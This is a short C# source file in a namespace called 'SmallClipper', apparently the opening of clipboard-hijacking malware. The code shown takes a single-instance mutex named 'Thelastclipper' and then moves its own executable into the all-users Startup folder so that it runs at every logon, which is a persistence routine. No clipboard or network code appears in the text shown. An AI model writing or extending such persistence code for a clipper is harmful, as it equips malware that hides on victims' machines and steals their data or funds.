namespace SmallClipper;

using System.Security.AccessControl;
using System.Threading;
using System;
using System.Diagnostics;
using System.IO;
class Program
{
    static void Main()
    {
        bool autorun = true;
        var mutex = new System.Threading.Mutex(true, "Thelastclipper", out bool createdNew);
        if (!createdNew) return;
        if (autorun == true)
        {
            string self = Process.GetCurrentProcess().MainModule.FileName;
            string dest = Path.Combine(
                Environment.GetFolderPath(Environment.SpecialFolder.CommonStartup),
                Path.GetFileName(self)
            );
            File.Move(self, dest, overwrite: true);
        }
    }
}